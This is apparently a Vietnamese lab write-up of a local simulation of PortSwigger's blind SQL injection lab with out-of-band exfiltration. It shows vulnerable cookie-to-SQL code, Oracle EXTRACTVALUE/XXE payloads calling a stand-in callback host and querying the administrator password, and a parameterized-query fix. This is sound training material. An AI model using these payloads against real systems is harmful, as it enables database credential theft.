# Blind SQL injection with out-of-band data exfiltration

## 1. Origin and objective

Lab này dựa trên [bài PortSwigger](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration). Response analytics không hiển thị kết quả query. Mục tiêu là tạo callback mang password administrator, đọc giá trị trong interaction log local, rồi đăng nhập administrator.

Collector local chỉ mô phỏng OOB interaction; nó không gửi DNS thật và không thay thế Burp Collaborator.

## 2. Build and access the lab

Chạy lệnh trong thư mục lab:

```powershell
docker compose up --build -d
```

Mở `http://localhost:8503`. Hộp callback ở `http://localhost:8503/interactions.php`. Dừng lab tại đây bằng `docker compose down`.

## 3. Source code analysis and root cause

Đoạn xử lý trong `visit()` của [app/app.py](app/app.py):

```python
tracking = unquote_plus(request.cookies.get("TrackingId", "demo"))  # Source: cookie do client kiểm soát, được decode trước khi dùng.
query = f"SELECT tracking_id FROM analytics WHERE tracking_id = '{tracking}'"  # Lỗi: ghép cookie trực tiếp vào cú pháp SQL.

if MODE in {"oob", "oob-exfil"}:
    domains = re.findall(
        r"(?:[A-Za-z0-9-]+\.)+(?:local|net|test|com)", tracking, re.I
    )  # Adapter local nhận diện callback; không chạy SQL/XML hoặc phát DNS thật.
    if domains and "EXTRACTVALUE" in query.upper() and "XMLTYPE" in query.upper():
        hostname = domains[-1]
        if MODE == "oob-exfil" and re.search(
            r"SELECT\s+password\s+FROM\s+users\s+WHERE\s+username",
            query,
            re.I,
        ):
            hostname = f"{ADMIN_PASSWORD}.{hostname}"  # Mô phỏng đưa dữ liệu truy vấn vào hostname.

        async def record_interaction() -> None:
            global SOLVED
            await asyncio.sleep(0.15)
            INTERACTIONS.append({"type": "DNS lookup", "host": hostname})
            if MODE == "oob":
                SOLVED = True

        asyncio.create_task(record_interaction())  # Sink OOB mô phỏng ghi interaction bất đồng bộ.
```

Tại `visit()`, cookie `TrackingId` được decode rồi ghép vào SQL. Khi input chứa callback host và các marker `EXTRACTVALUE`/`XMLTYPE`, adapter nhận diện thêm mẫu subquery đọc password và gắn `ADMIN_PASSWORD` vào hostname. Đây là logic mô phỏng: không có Oracle query được thực thi hay DNS thật được gửi.

`record_interaction()` ghi hostname chứa secret vào log, còn response gốc không hiển thị kết quả query. Attacker đọc password tại `/interactions.php` rồi dùng nó ở `/login`. Root cause được mô phỏng là SQL injection kết hợp kênh OOB mang dữ liệu; khác với lab trước, callback không chỉ chứa hostname cố định mà còn chứa secret.

```mermaid
flowchart LR
    A["Cookie TrackingId"] --> B["Decode và ghép vào SQL"]
    B --> C["Biểu thức đọc password"]
    C --> D["Tạo callback hostname"]
    D --> E["OOB interaction log"]
    E --> F["Đăng nhập administrator"]
```

## 4. Reproduce the lab step by step

### Step 1 — Record the baseline

Gửi `GET /` qua Burp và ghi cookie `TrackingId`. Giá trị bình thường trả response thông thường, không hiển thị kết quả query.

### Step 2 — Confirm the OOB channel

Trong lab gốc, dùng domain Collaborator duy nhất. Mô hình local chấp nhận dạng probe Oracle sau:

```text
x' UNION SELECT EXTRACTVALUE(xmltype('<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://probe.oob-test.local/">%remote;]>'),'/l') FROM dual--
```

Quote đóng cookie string; XML external entity tham chiếu đến host; `XMLTYPE` parse XML; `EXTRACTVALUE` buộc đánh giá. Bước này chỉ xác nhận có callback.

### Step 3 — Request an expression that retrieves the secret

Gửi cookie sau dưới dạng URL-encoded trong Repeater:

```text
x' UNION SELECT EXTRACTVALUE(xmltype('<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://probe.oob-test.local/">%remote;]>'),'/l') FROM dual WHERE (SELECT password FROM users WHERE username='administrator') IS NOT NULL--
```

Subquery chỉ rõ hàng và cột nhạy cảm. Interaction log local sẽ ghi password seed trong một hostname label. Cú pháp payload thực tế phụ thuộc database; ví dụ này khớp biểu thức simulator nhận diện.

### Step 4 — Complete the objective

Đăng nhập bằng `administrator` và password vừa thu được. Lab chỉ solved khi đăng nhập thành công, không phải lúc mới thấy callback.

## 5. Secure fix

Dùng parameterized query để cookie luôn là dữ liệu:

```python
cursor.execute(
    "SELECT tracking_id FROM analytics WHERE tracking_id = %s",
    (tracking_id,),
)
```

Đồng thời giới hạn quyền của analytics database role, bỏ XML/network feature không cần thiết và giới hạn egress từ database.

## 6. Conclusion

Cookie do attacker kiểm soát đi vào SQL động và có thể kích hoạt outbound interaction. Đưa secret vào callback hostname biến blind injection thành kênh exfiltration dù HTTP response không đổi.
